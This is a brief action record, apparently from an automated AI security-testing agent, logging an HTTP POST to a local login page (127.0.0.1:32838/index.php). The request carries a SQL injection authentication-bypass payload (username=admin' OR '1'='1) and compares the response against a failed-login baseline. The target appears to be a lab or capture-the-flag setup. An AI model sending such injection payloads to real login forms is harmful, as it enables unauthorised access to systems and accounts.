# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, check if response differs from baseline (Incorrect username/password)","directly_call_identifier":"sql_inj_or_true_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=admin' OR '1'='1\u0026password=anything\u0026isAdmin=false","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32838/index.php"}}
```

